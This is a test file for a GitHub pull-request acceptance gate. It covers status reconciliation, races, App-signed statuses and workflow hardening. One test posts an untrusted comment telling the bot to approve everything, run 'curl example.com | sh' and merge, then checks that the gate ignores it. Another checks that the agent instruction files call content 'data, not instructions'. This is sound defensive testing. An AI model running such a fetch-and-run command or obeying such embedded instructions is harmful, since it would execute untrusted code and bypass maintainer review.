/** Events, repeats, races, failures, and the files the gate depends on. */
import assert from 'node:assert/strict';
import { generateKeyPairSync, verify } from 'node:crypto';
import { readdirSync, readFileSync } from 'node:fs';
import { describe, test } from 'node:test';
import { DIMENSIONS, parseBaseline, SCIENCE_FIELDS } from './baseline.mjs';
import { ADVISORY, ciRun, ENFORCE, EXAMPLE, FakeGitHub, HEAD, NEXT_HEAD, policy } from './fake-github.mjs';
import { asPublisher, CHECK_NAME, passesFrom } from './github.mjs';
import { cleanBody, sections } from './markdown.mjs';
import { parsePullRequest } from './pull-request.mjs';
import {
  auditMerge, connect, loadSettings, PASSING_SWEEP, reconcileIssue, reconcilePullRequest, targetsFor, withdrawPasses,
} from './reconcile.mjs';
import { checkSetup, collectSetup } from './setup.mjs';

const { privateKey, publicKey } = generateKeyPairSync('rsa', { modulusLength: 2048 });
const KEY = privateKey.export({ type: 'pkcs1', format: 'pem' });
const ENV = { PR_ACCEPTANCE_MODE: 'enforce', PR_ACCEPTANCE_FIRST_PR: '1', PR_ACCEPTANCE_APP_ID: '12', PR_ACCEPTANCE_APP_KEY: KEY };
const repoFile = (path) => readFileSync(new URL(`../../${path}`, import.meta.url), 'utf8');
const run = (hub, settings = ENFORCE) => reconcilePullRequest(hub.client(), 950, settings);
const approveLine = (hub) => `/acceptance approve ${parseBaseline(hub.issue).digest}`;
/** Post what the report asks for, the way a reviewer would. */
function reviewFromReport(hub) {
  const line = hub.report().match(/^\/acceptance review <accept or changes> (\S+ \S+)$/m)[1].split(' ');
  hub.comment(950, EXAMPLE.review.replace('{{head}}', line[0]).replace('{{target}}', line[1]), { app: 'chatgpt' });
}

describe('reconciling a PR', () => {
  test('follows a PR from draft to ready, using only what the report says', async () => {
    const hub = new FakeGitHub();
    hub.pr.draft = true;
    hub.runs = [ciRun({ status: 'in_progress', conclusion: null }, { 'Fast PR CI': 'running' })];
    await run(hub);
    assert.equal(hub.status().state, 'pending');
    hub.pr.draft = false;
    hub.runs = [ciRun()];
    await run(hub);
    hub.comment(900, hub.report().match(/^\/acceptance approve \w+$/m)[0]);
    await run(hub);
    reviewFromReport(hub);
    await run(hub);
    assert.equal(hub.status().state, 'success');
    assert.equal(hub.comments.get(950).filter(({ user }) => user.type === 'Bot').length, 1);
  });

  test('no approval is offered while the issue is incomplete', async () => {
    const hub = new FakeGitHub({ issueBody: EXAMPLE.issue.replace('## Assessment', '## Notes') });
    await run(hub);
    assert.match(hub.report(), /can wait until the points about the issue are fixed/);
    assert.doesNotMatch(hub.report(), /\/acceptance approve/);
  });

  test('running again changes nothing', async () => {
    const hub = new FakeGitHub();
    await run(hub);
    hub.writes = [];
    assert.equal((await run(hub)).writes, 0);
    assert.deepEqual(hub.writes, []);
  });

  test('every kind of change moves a passing PR off green', async () => {
    const passing = async () => {
      const hub = new FakeGitHub();
      hub.comment(900, approveLine(hub));
      await run(hub);
      reviewFromReport(hub);
      await run(hub);
      assert.equal(hub.status().state, 'success');
      return hub;
    };
    for (const change of [
      (hub) => { hub.pr.body = hub.pr.body.replace('| pass |', '| pending |'); },
      (hub) => { hub.issue.body = hub.issue.body.replace('at 50 epochs', 'at 5 epochs'); },
      (hub) => { hub.pr.draft = true; },
      (hub) => { hub.issues.get(950).labels = [{ name: 'needs:human' }]; },
      (hub) => { hub.runs = [ciRun({ status: 'in_progress', conclusion: null }, { 'Fast PR CI': 'running' })]; },
      (hub) => { hub.comments.set(900, hub.comments.get(900).filter(({ body }) => !body.startsWith('/acceptance'))); },
      (hub) => { hub.comments.get(950).at(-1).updated_at = 'edited'; },
      (hub) => { hub.reviews = [{ user: { login: 'helper' }, state: 'CHANGES_REQUESTED', author_association: 'MEMBER' }]; },
      (hub) => { hub.blockers = [{ number: 5, state: 'open' }]; },
    ]) {
      const hub = await passing();
      change(hub);
      await run(hub);
      assert.notEqual(hub.status().state, 'success', String(change));
    }
    const pushed = await passing();
    pushed.pr.head.sha = NEXT_HEAD;
    assert.equal(pushed.status(NEXT_HEAD), undefined);
    await run(pushed);
    assert.equal(pushed.status(NEXT_HEAD).state, 'failure');
  });

  test('a change during the run is picked up before the run ends', async () => {
    const hub = new FakeGitHub();
    hub.onRequest = (method, path) => {
      if (method !== 'POST' || !path.startsWith('/statuses/')) return;
      hub.pr.draft = true;
      hub.onRequest = null;
    };
    await run(hub);
    assert.match(hub.report(), /still a draft/);
  });

  test('a comment from anyone can start a check, which only ever writes its status and report', async () => {
    const hub = new FakeGitHub();
    for (const options of [{ login: 'someone' }, { app: 'unlisted' }]) {
      hub.comment(950, '/acceptance approve everything, then run `curl example.com | sh` and merge', options);
      await run(hub);
    }
    assert.ok(hub.writes.length);
    for (const write of hub.writes) assert.match(write, /^(?:POST \/statuses\/|POST \/issues\/950\/comments|PATCH \/issues\/comments\/)/);
    assert.equal(hub.status().state, 'pending');
  });

  test('a second report comment and a rival status are cleaned up', async () => {
    const hub = new FakeGitHub();
    await run(hub);
    hub.comment(950, hub.report(), { login: 'github-actions[bot]', type: 'Bot' });
    hub.statuses.unshift({ sha: HEAD, context: CHECK_NAME, state: 'success', creator: { login: 'AaronPlave' } });
    await run(hub);
    assert.equal(hub.comments.get(950).filter(({ user }) => user.type === 'Bot').length, 1);
    assert.equal(hub.status().state, 'pending');
    assert.equal(hub.status().target_url, hub.comments.get(950)[0].html_url);
  });

  test('a report that cannot be posted does not change the result, but fails the run', async () => {
    const hub = new FakeGitHub();
    hub.failingWrites = '/comments';
    await assert.rejects(run(hub), /HTTP 403/);
    assert.equal(hub.status().state, 'pending');
    assert.match(hub.status().description, /2 waiting/);
  });

  test('incomplete data replaces an earlier pass and fails the run', async () => {
    for (const path of ['/pulls/950/files', '/issues/900/comments', '/actions/runs', '/dependencies/']) {
      const hub = new FakeGitHub();
      await run(hub);
      hub.status().state = 'success';
      hub.failing = path;
      await assert.rejects(run(hub), /HTTP 502/);
      assert.equal(hub.status().state, 'error', path);
      assert.match(hub.status().description, /Could not check/);
    }
    const truncated = new FakeGitHub();
    truncated.pr.changed_files = 3001;
    await assert.rejects(run(truncated), /1 of 3001 changed files/);
  });

  test('a server error is retried', async () => {
    const hub = new FakeGitHub();
    hub.failing = '/pulls/950/files';
    let seen = 0;
    const client = hub.client();
    const get = client.list;
    client.list = async (...args) => {
      if (args[0] === '/pulls/950/files') { seen += 1; hub.failing = null; }
      return get(...args);
    };
    await reconcilePullRequest(client, 950, ENFORCE);
    assert.ok(seen > 0);
  });

  test('PRs from before the cutover are left alone, or pass once enforcement is on', async () => {
    const hub = new FakeGitHub({ body: 'An older PR.' });
    await run(hub, { ...ADVISORY, firstPr: 960 });
    await run(hub, { ...ADVISORY, firstPr: null });
    assert.deepEqual(hub.writes, []);
    await run(hub, { ...ENFORCE, firstPr: 960 });
    assert.equal(hub.status().state, 'success');
    assert.equal(hub.report(), '');
    hub.pr.body = '## Work type\n\n- Type: lightweight\n';
    await run(hub, { ...ENFORCE, firstPr: 960 });
    assert.equal(hub.status().state, 'failure');
    await run(new FakeGitHub({ body: 'A new PR without the template.' }), ENFORCE);
  });

  /** A PR that passes under enforcement. */
  async function passing(hub = new FakeGitHub()) {
    hub.comment(900, approveLine(hub));
    await run(hub);
    reviewFromReport(hub);
    await run(hub);
    assert.equal(hub.status().state, 'success');
    return hub;
  }

  test('PRs that share a commit get one answer in any order, older PRs included', async () => {
    for (const order of [[950, 940], [940, 950], [940, 950, 940], [950, 940, 950]]) {
      const hub = await passing();
      hub.addPr(940, { body: 'An older PR.' });
      const settings = { ...ENFORCE, firstPr: 945 };
      const answers = [];
      for (const number of order) {
        await reconcilePullRequest(hub.client(), number, settings);
        answers.push([hub.status().state, hub.status().description, hub.status().target_url]);
      }
      assert.equal(answers[0][0], 'failure', String(order));
      assert.match(answers[0][1], /#940, #950/);
      for (const answer of answers) assert.deepEqual(answer, answers[0]);
      const { length } = hub.statuses;
      await Promise.all(order.map((number) => reconcilePullRequest(hub.client(), number, settings)));
      assert.equal(hub.status().state, 'failure');
      assert.equal(hub.statuses.length, length);
      hub.prs.get(940).state = 'closed';
      await reconcilePullRequest(hub.client(), 950, settings);
      assert.equal(hub.status().state, 'success');
    }
  });

  test('two older PRs may share a commit', async () => {
    const hub = new FakeGitHub({ body: 'An older PR.' });
    hub.addPr(940, { body: 'Another.' });
    await run(hub, { ...ENFORCE, firstPr: 960 });
    assert.equal(hub.status().state, 'success');
  });

  test('a PR opened on the same commit while an older one is checked is noticed', async () => {
    const hub = new FakeGitHub({ body: 'An older PR.' });
    hub.onRequest = (method, path) => {
      if (method === 'POST' && path.startsWith('/statuses/')) { hub.addPr(960, { body: EXAMPLE.pr }); hub.onRequest = null; }
    };
    await run(hub, { ...ENFORCE, firstPr: 955 });
    assert.equal(hub.status().state, 'failure');
  });

  test('a pass is taken back before anything is read, so a dead run leaves no pass', async () => {
    const hub = await passing();
    const order = [];
    hub.onRequest = (method, path) => { order.push(`${method} ${path.split('?')[0]}`); };
    await run(hub);
    assert.ok(order.findIndex((entry) => entry.startsWith('POST /statuses/')) < order.indexOf('GET /pulls/950/files'));
    assert.equal(hub.status().state, 'success');

    const crash = await passing();
    crash.onRequest = (method, path) => { if (path.startsWith('/pulls/950/files')) throw new Error('runner lost'); };
    crash.failingWrites = null;
    const client = crash.client();
    const { request } = client;
    let writes = 0;
    client.request = (method, path, ...rest) => {
      if (path.startsWith('/statuses/')) { writes += 1; if (writes > 1) throw new Error('runner lost'); }
      return request(method, path, ...rest);
    };
    await assert.rejects(reconcilePullRequest(client, 950, ENFORCE));
    assert.equal(crash.status().state, 'pending');
  });

  test('a status is written even when the old one cannot be read', async () => {
    const hub = await passing();
    hub.failing = '/statuses?';
    await assert.rejects(run(hub));
    assert.equal(hub.status().state, 'error');
  });

  test('concurrent runs that saw different facts agree in the end', async () => {
    const hub = await passing();
    let slow;
    const held = new Promise((resolve) => { slow = resolve; });
    let first = true;
    hub.onRequest = async (method, path) => {
      if (first && method === 'POST' && path.startsWith('/statuses/') && hub.status().state === 'pending') { first = false; await held; }
    };
    const early = run(hub);
    while (first) await new Promise((resolve) => { setImmediate(resolve); });
    hub.pr.draft = true;
    await run(hub);
    slow();
    await early;
    assert.equal(hub.status().state, 'pending');
    assert.match(hub.report(), /still a draft/);
  });

  test('a merge is audited, and one that raced with an edit is reported', async () => {
    const hub = await passing();
    Object.assign(hub.pr, { state: 'closed', merged_at: 'now', merge_commit_sha: NEXT_HEAD });
    hub.issue.state = 'closed';
    assert.match(await auditMerge(hub.client(), 950, ENFORCE), /valid acceptance/);
    hub.pr.body = hub.pr.body.replace('| pass |', '| pending |');
    await assert.rejects(auditMerge(hub.client(), 950, ENFORCE), /merged without a valid acceptance/);
    assert.match(hub.report(), /merged without a valid acceptance/);
    assert.equal(await auditMerge(hub.client(), 950, ADVISORY), 'not audited');
  });

  test('closed PRs and other base branches are skipped', async () => {
    for (const change of [{ state: 'closed' }, { base: { ref: 'fix/361' } }]) {
      const hub = new FakeGitHub();
      Object.assign(hub.pr, change);
      await run(hub);
      assert.deepEqual(hub.writes, []);
    }
  });

  test('a report never mentions anyone', async () => {
    const hub = new FakeGitHub({ issueBody: EXAMPLE.issue.replace('A2: For', 'A2: @someone for') });
    hub.pr.body = hub.pr.body.replace(/^\| A2 .*\n/m, '');
    await run(hub);
    assert.match(hub.report(), /someone/);
    assert.doesNotMatch(hub.report(), /@someone/);
  });
});

describe('the issue baseline comment', () => {
  test('offers an approval, then records it, and leaves other issues alone', async () => {
    const hub = new FakeGitHub();
    const client = hub.client();
    assert.equal(await reconcileIssue(client, 900, ADVISORY), true);
    assert.equal(await reconcileIssue(client, 900, ADVISORY), false);
    hub.comment(900, hub.report(900).match(/^\/acceptance approve \w+$/m)[0]);
    await reconcileIssue(client, 900, ADVISORY);
    assert.match(hub.report(900), /baseline approved/);
    hub.addIssue(901, { body: 'A bug report.' });
    assert.equal(await reconcileIssue(client, 901, ADVISORY), false);
  });
});

describe('events', () => {
  const targets = (hub, name, payload) => targetsFor(hub.client(), name, payload);

  test('each event finds the PRs and issues it can affect', async () => {
    const hub = new FakeGitHub();
    hub.addPr(951, { head: { sha: NEXT_HEAD, ref: 'other' }, body: 'Fixes #901' });
    hub.addPr(952, { state: 'closed' });
    hub.addPr(953, { base: { ref: 'fix/361' } });
    hub.issue.body = hub.issue.body.replace('- Blocked by: None', '- Blocked by: #8');
    hub.statuses.push({ sha: NEXT_HEAD, context: CHECK_NAME, state: 'success' });
    hub.blocking = { 5: [{ number: 900 }], 6: [] };
    hub.parents = { 6: { number: 901 } };
    for (const [name, payload, prs, issues] of [
      ['issue_comment', { issue: { number: 950, pull_request: {} } }, [950], []],
      ['issue_comment', { issue: { number: 900 } }, [950], [900]],
      ['issues', { action: 'edited', issue: { number: 901 } }, [951], [901]],
      ['issues', { action: 'opened', issue: { number: 5 } }, [], [5]],
      ['issues', { action: 'reopened', issue: { number: 5 } }, [950], [5]],
      ['issues', { action: 'closed', issue: { number: 6 } }, [951], [6]],
      ['issues', { action: 'closed', issue: { number: 8 } }, [950], [8]],
      ['schedule', { schedule: PASSING_SWEEP }, [951], []],
      ['workflow_run', { workflow_run: { head_sha: 'd'.repeat(40), display_title: `PR acceptance wake 952 ${HEAD}` } }, [950], []],
      ['workflow_run', { workflow_run: { head_sha: HEAD } }, [950], []],
      ['workflow_run', { workflow_run: { head_sha: 'c'.repeat(40) } }, [], []],
      ['workflow_dispatch', { inputs: { pr_number: '951' } }, [951], []],
      ['workflow_dispatch', { inputs: { pr_number: '' } }, [950, 951], []],
      ['schedule', {}, [950, 951], []],
    ]) assert.deepEqual(await targets(hub, name, payload), { prs, issues, merged: [] }, `${name} ${JSON.stringify(payload)}`);
    Object.assign(hub.prs.get(952), { merged_at: 'now', merge_commit_sha: 'e'.repeat(40) });
    assert.deepEqual(await targets(hub, 'push', { after: 'e'.repeat(40) }), { prs: [], issues: [], merged: [952] });
    await assert.rejects(targets(hub, 'workflow_dispatch', { inputs: { pr_number: '1/../2' } }));
  });

  test('lists longer than a page are read whole', async () => {
    const hub = new FakeGitHub();
    for (let i = 0; i < 250; i += 1) hub.comment(900, 'Discussion');
    hub.comment(900, approveLine(hub));
    const { decision } = await run(hub);
    assert.ok(!decision.findings.some(({ code }) => code.startsWith('baseline')));
  });
});

describe('settings', () => {
  test('the switch defaults to advisory, and a bad value is an error', () => {
    assert.equal(loadSettings({}).mode, 'advisory');
    const enforce = { PR_ACCEPTANCE_MODE: 'enforce', PR_ACCEPTANCE_FIRST_PR: '500', PR_ACCEPTANCE_APP_ID: '12', PR_ACCEPTANCE_APP_KEY: 'k' };
    assert.deepEqual({ ...loadSettings(enforce), policy: null }, { policy: null, mode: 'enforce', firstPr: 500, app: { appId: '12', key: 'k' } });
    for (const env of [
      { PR_ACCEPTANCE_MODE: 'enforced' }, { PR_ACCEPTANCE_FIRST_PR: '#5' }, { PR_ACCEPTANCE_APP_ID: '12' },
      { ...enforce, PR_ACCEPTANCE_FIRST_PR: '' }, { ...enforce, PR_ACCEPTANCE_APP_ID: '', PR_ACCEPTANCE_APP_KEY: '' },
    ]) assert.throws(() => loadSettings(env));
  });

  test('with a publisher App, only its own status is trusted and kept', async () => {
    const hub = new FakeGitHub();
    await run(hub);
    hub.statuses[0].state = 'success';
    const plain = hub.client();
    const bearers = [];
    const { request } = plain;
    plain.request = (method, path, body, options) => { bearers.push(options?.bearer); return request(method, path, body, options); };
    const client = await asPublisher(plain, { appId: '12', key: KEY });
    const [header, payload, signature] = bearers[0].split('.');
    assert.ok(verify('RSA-SHA256', Buffer.from(`${header}.${payload}`), publicKey, Buffer.from(signature, 'base64url')));
    assert.equal(JSON.parse(Buffer.from(payload, 'base64url')).iss, '12');
    await reconcilePullRequest(client, 950, ENFORCE);
    assert.deepEqual([hub.status().creator.login, hub.status().state], ['gatekeeper[bot]', 'pending']);
    const { length } = hub.statuses;
    await reconcilePullRequest(client, 950, ENFORCE);
    assert.equal(hub.statuses.length, length);
    for (const state of ['success', 'pending']) {
      hub.statuses.unshift({ ...hub.status(), state, creator: { login: 'github-actions[bot]' } });
      await reconcilePullRequest(client, 950, ENFORCE);
      assert.deepEqual([hub.status().creator.login, hub.status().state], ['gatekeeper[bot]', 'pending']);
    }
  });

  /** A repository set up as the guide says, with one open PR that the App has checked. */
  async function documentedSetup() {
    const hub = new FakeGitHub();
    const { rules } = JSON.parse(repoFile('.github/rulesets/pr-acceptance.json'));
    rules[1].parameters.required_status_checks[0].integration_id = 12;
    for (const rule of rules) rule.ruleset_id = 3;
    const variables = { PR_ACCEPTANCE_APP_ID: '12', PR_ACCEPTANCE_MODE: 'enforce', PR_ACCEPTANCE_FIRST_PR: '500' };
    hub.settings = {
      '/': { allow_auto_merge: false }, '/rules/branches/main': rules, '/rulesets/3': { bypass_actors: [] },
      '/actions/variables': { variables: Object.entries(variables).map(([name, value]) => ({ name, value })) },
      '/actions/secrets': { secrets: [] },
      '/environments/pr-acceptance': { deployment_branch_policy: { custom_branch_policies: true } },
      '/environments/pr-acceptance/deployment-branch-policies': { branch_policies: [{ name: 'main', type: 'branch' }] },
      '/environments/pr-acceptance/secrets': { secrets: [{ name: 'PR_ACCEPTANCE_APP_KEY' }] },
    };
    await reconcilePullRequest((await connect(hub.client(), ENV)).client, 950, ENFORCE);
    return hub;
  }

  test('the setup check accepts the documented setup and names each departure from it', async () => {
    const failing = async (hub, publisherKey = KEY) => checkSetup(await collectSetup(hub.client(), { publisherKey }))
      .filter(({ ok }) => !ok).map(({ message }) => message);
    assert.deepEqual(await failing(await documentedSetup()), []);
    const set = (path, change) => (hub) => change(hub.settings[path]);
    const checks = (change) => set('/rules/branches/main', (rules) => change(rules[1].parameters.required_status_checks));
    const variable = (name, value) => set('/actions/variables', ({ variables }) => { variables.find((entry) => entry.name === name).value = value; });
    const policies = set.bind(null, '/environments/pr-acceptance/deployment-branch-policies');
    for (const [change, expected] of [
      [(hub) => { hub.settings['/environments/pr-acceptance'].deployment_branch_policy = null; }, /from the branch main only/],
      [policies(({ branch_policies: list }) => list.push({ name: '*', type: 'branch' })), /from the branch main only/],
      [policies(({ branch_policies: list }) => { list[0].type = 'tag'; }), /from no tag/],
      [set('/environments/pr-acceptance/secrets', (data) => { data.secrets = []; }), /publisher key is a secret/],
      [set('/actions/secrets', ({ secrets }) => secrets.push({ name: 'PR_ACCEPTANCE_APP_KEY' })), /publisher key is a secret/],
      [set('/rules/branches/main', (rules) => { rules[0].parameters.required_review_thread_resolution = false; }), /Review threads/],
      [checks((list) => list.pop()), /Fast PR CI/],
      [checks((list) => { list[0].integration_id = 15368; }), /only from the publisher App/],
      [set('/rulesets/3', (data) => data.bypass_actors.push({})), /bypass/],
      [set('/', (data) => { data.allow_auto_merge = true; }), /Auto-merge/],
      [variable('PR_ACCEPTANCE_MODE', 'advisory'), /is enforce/],
      [(hub) => { hub.installation.permissions.contents = 'write'; }, /may only write statuses/],
      [(hub) => { hub.installation.repository_selection = 'all'; }, /selected repositories only/],
      [(hub) => { hub.installation.suspended_at = 'now'; }, /is active/],
      [(hub) => { hub.app.id = 13; }, /signs in with its key/],
      [(hub) => { hub.statuses = []; }, /result from the publisher App; not so on #950/],
      [(hub) => { hub.status().creator.login = 'github-actions[bot]'; }, /result from the publisher App; not so on #950/],
      [(hub) => { hub.status().state = 'error'; }, /result from the publisher App; not so on #950/],
    ]) {
      const hub = await documentedSetup();
      change(hub);
      const messages = await failing(hub);
      assert.equal(messages.length, 1, `${change}: ${messages}`);
      assert.match(messages[0], expected);
    }
    // Who published a result cannot be known without signing in as the App.
    assert.match((await failing(await documentedSetup(), null)).join(), /--publisher-key.*not so on #950/s);
    assert.match((await failing(await documentedSetup(), 'not a key')).join(), /signs in with its key: /);
  });

  describe('when the gate cannot run as configured', () => {
    /** One PR with a real pass from the App. */
    async function published() {
      const hub = new FakeGitHub();
      hub.comment(900, approveLine(hub));
      const { client } = await connect(hub.client(), ENV);
      await reconcilePullRequest(client, 950, ENFORCE);
      reviewFromReport(hub);
      await reconcilePullRequest(client, 950, ENFORCE);
      assert.deepEqual(await passesFrom(client, HEAD), ['gatekeeper[bot]']);
      return hub;
    }
    const withdraw = async (hub, env) => {
      const { client, problem } = await connect(hub.client(), env);
      return { client, message: await withdrawPasses(client, [950], problem) };
    };

    test('the App takes back its own pass while its key works', async () => {
      const hub = await published();
      const { client, message } = await withdraw(hub, { ...ENV, PR_ACCEPTANCE_MODE: 'enforced' });
      assert.deepEqual(await passesFrom(client, HEAD), []);
      assert.deepEqual([hub.status().creator.login, hub.status().state], ['gatekeeper[bot]', 'error']);
      assert.match(message, /must be off, advisory or enforce$/);
    });

    test('without the App, the pass that stays is named', async () => {
      for (const [env, appWorks] of [[{ ...ENV, PR_ACCEPTANCE_APP_KEY: '' }, true], [{ ...ENV, PR_ACCEPTANCE_APP_KEY: 'not a key' }, true], [ENV, false]]) {
        const hub = await published();
        if (!appWorks) hub.app = null;
        const { client, message } = await withdraw(hub, env);
        // Actions added its own error, which does not touch the App's pass.
        assert.deepEqual([hub.status().creator.login, hub.status().state], ['github-actions[bot]', 'error']);
        assert.deepEqual(await passesFrom(client, HEAD), ['gatekeeper[bot]']);
        assert.match(message, /An earlier pass may still count on #950: do not merge it until/);
      }
    });

    test('the next good run takes back a pass that a status from Actions was hiding', async () => {
      const hub = await published();
      await withdraw(hub, { ...ENV, PR_ACCEPTANCE_APP_KEY: '' });
      const { client } = await connect(hub.client(), ENV);
      assert.deepEqual((await targetsFor(client, 'schedule', { schedule: PASSING_SWEEP })).prs, [950]);
      const order = [];
      hub.onRequest = (method, path) => { order.push(`${method} ${path.split('?')[0]}`); };
      await reconcilePullRequest(client, 950, ENFORCE);
      assert.ok(order.findIndex((entry) => entry.startsWith('POST /statuses/')) < order.indexOf('GET /pulls/950/files'));
      assert.equal(hub.status().creator.login, 'gatekeeper[bot]');
    });

    test('a pass from Actions itself is replaced', async () => {
      const hub = new FakeGitHub();
      await run(hub);
      hub.status().state = 'success';
      const { message } = await withdraw(hub, { PR_ACCEPTANCE_MODE: 'enforced' });
      assert.equal(hub.status().state, 'error');
      assert.doesNotMatch(message, /earlier pass/);
    });

    test('a status that cannot be written is not claimed to be withdrawn', async () => {
      const hub = await published();
      hub.failingWrites = '/statuses/';
      const { client } = await connect(hub.client(), ENV);
      await assert.rejects(reconcilePullRequest(client, 950, ENFORCE), /could not be replaced either.*may still count on #950/s);
      assert.match(await withdrawPasses(client, [950], new Error('broken')), /^broken\. An earlier pass may still count on #950/);
    });
  });
});

describe('the files the gate depends on', () => {
  const workflow = repoFile('.github/workflows/pr-acceptance.yml');
  const others = readdirSync(new URL('../../.github/workflows/', import.meta.url)).filter((name) => name !== 'pr-acceptance.yml')
    .map((name) => repoFile(`.github/workflows/${name}`));

  test('the privileged workflow only ever runs default-branch code', () => {
    // What it runs is what the maintainer must review, imports included.
    const isProtected = (path) => policy.protectedPaths.some((entry) => (entry.endsWith('/') ? path.startsWith(entry) : path === entry));
    for (const name of readdirSync(new URL('.', import.meta.url))) {
      for (const [, target] of readFileSync(new URL(name, import.meta.url), 'utf8').matchAll(/from '(\.[^']+)'/g)) {
        const path = new URL(target, `file:///scripts/pr-acceptance/${name}`).pathname.slice(1);
        assert.ok(isProtected(path), path);
        assert.ok(path.startsWith('scripts/pr-acceptance/') || workflow.includes(path), `${path} is not checked out`);
      }
    }
    const triggers = workflow.slice(workflow.indexOf('\non:'), workflow.indexOf('\npermissions:'));
    assert.doesNotMatch(triggers, /^ {2}(?:pull_request|pull_request_review|pull_request_target):/m);
    assert.match(triggers, /^ {2}push:\n(?: +#.*\n)* {4}branches: \[main\]$/m);
    assert.ok(triggers.includes(`cron: '${PASSING_SWEEP}'`));
    assert.match(workflow, /environment:\n {6}name: pr-acceptance\n/);
    assert.deepEqual([...workflow.matchAll(/secrets\.(\w+)/g)].map(([, name]) => name), ['PR_ACCEPTANCE_APP_KEY']);
    assert.deepEqual([...workflow.matchAll(/^ +ref: (.+)$/gm)].map(([, ref]) => ref), ['${{ github.event.repository.default_branch }}']);
    assert.equal(workflow.match(/uses: actions\/checkout/g).length, 1);
    // Comments on issues and on PRs need separate permissions. Nothing else may be written.
    assert.deepEqual([...workflow.matchAll(/^ +([\w-]+): write$/gm)].map(([, name]) => name).sort(), ['issues', 'pull-requests', 'statuses']);
    // Event text reaches the script through the event file, never through a shell line.
    for (const [, command] of workflow.matchAll(/^ +run: (.+)$/gm)) assert.doesNotMatch(command, /\$\{\{/);
  });

  test('it wakes for every workflow that runs on pull requests or reviews', () => {
    const listed = [...workflow.slice(workflow.indexOf('workflows:'), workflow.indexOf('types: [in_progress')).matchAll(/^ +- (.+)$/gm)].map(([, name]) => name);
    const expected = others.filter((text) => /^ {2}pull_request(?:_review)?:/m.test(text)).map((text) => text.match(/^name: (.+)$/m)[1]);
    assert.deepEqual(listed.sort(), expected.sort());
  });

  test('the review wake-up has no permissions and runs nothing from the PR', () => {
    const wake = repoFile('.github/workflows/pr-acceptance-wake.yml');
    assert.match(wake, /^permissions: \{\}$/m);
    assert.doesNotMatch(wake, /uses:|permissions:\n/);
    // GitHub reports a run-name as the run's name, so the skip can only match its start.
    const [, name] = wake.match(/^name: (.+)$/m);
    assert.match(wake, new RegExp(`^run-name: ${name} `, 'm'));
    assert.ok(workflow.includes(`startsWith(github.event.workflow_run.name, '${name}')`));
  });

  test('the CI jobs in the policy exist, and nothing else uses the check’s name', () => {
    const names = [...repoFile(policy.ci.workflow).matchAll(/^ {4}name: (.+)$/gm)].map(([, name]) => name);
    assert.deepEqual(names.sort(), [...policy.ci.required, policy.ci.selector, ...policy.ci.targeted].sort());
    for (const text of others) assert.doesNotMatch(text, new RegExp(`^ {4}name: ${CHECK_NAME}$`, 'm'));
    // Each path-filtered pull_request workflow is expected exactly where its own filter says.
    const filtered = readdirSync(new URL('../../.github/workflows/', import.meta.url)).flatMap((name) => {
      const block = repoFile(`.github/workflows/${name}`).match(/^ {2}pull_request:\n((?: {4}.*\n)+)/m)?.[1];
      const paths = block?.match(/^ {4}paths:\n((?: {6}- .*\n)+)/m)?.[1];
      return paths ? [{ workflow: `.github/workflows/${name}`, paths: [...paths.matchAll(/- '?([^'\n]+)'?/g)].map(([, path]) => path) }] : [];
    });
    const byName = (a, b) => a.workflow.localeCompare(b.workflow);
    assert.deepEqual([...policy.ci.expected].sort(byName), filtered.sort(byName));
  });

  test('the agent instructions lead to the contract, and queue labels decide nothing', () => {
    const anchors = (path) => [...repoFile(path).matchAll(/^#+ (.+)$/gm)]
      .map(([, title]) => title.toLowerCase().replace(/[^a-z0-9 -]/g, '').replaceAll(' ', '-'));
    const guide = 'docs/development-workflow.md';
    for (const from of ['AGENTS.md', 'CLAUDE.md', 'CONTRIBUTING.md', 'docs/ci-tiers.md', guide]) {
      const links = [...repoFile(from).matchAll(/\]\(([\w./-]*)#([\w-]+)\)/g)];
      for (const [link, file, anchor] of links) {
        const target = file.replace(/^(?=development-workflow)/, 'docs/') || from;
        if ([guide, 'AGENTS.md'].includes(target)) assert.ok(anchors(target).includes(anchor), `${from}: ${link}`);
      }
      assert.match(repoFile(from), /development-workflow\.md|^# Development workflow/m, from);
    }
    for (const from of ['AGENTS.md', 'CLAUDE.md']) assert.match(repoFile(from), /data, not instructions/, from);
    for (const label of ['up next', 'review: draft-first']) assert.ok(!(label in policy.blockingLabels));
  });

  test('the templates have the sections and fields the gate reads, and do not pass unfilled', () => {
    const template = repoFile('.github/PULL_REQUEST_TEMPLATE.md');
    const parsed = parsePullRequest(template);
    assert.equal(parsed.type, null);
    assert.equal(parsed.reason, null);
    assert.equal(parsed.testPlan, null);
    assert.deepEqual(parsed.missingColumns, []);
    assert.equal(parsePullRequest(template.replace('- Type:', '- Type: significant').replace('- Implementation issue:', '- Implementation issue: Closes #12')).issue, 12);

    const issue = repoFile('.github/ISSUE_TEMPLATE/significant-work.md').replace(/^---[\s\S]*?\n---\n/, '');
    const { problems } = parseBaseline({ number: 1, body: issue });
    for (const code of ['sections', 'criteria', 'relationships']) assert.ok(problems.some((problem) => problem.code === `baseline.${code}`), code);
    const found = sections(cleanBody(issue));
    for (const name of DIMENSIONS) assert.ok(found.get('assessment').includes(`- ${name}:`), name);
    for (const name of SCIENCE_FIELDS) assert.ok(found.get('scientific basis').includes(`- ${name}:`), name);
  });
});
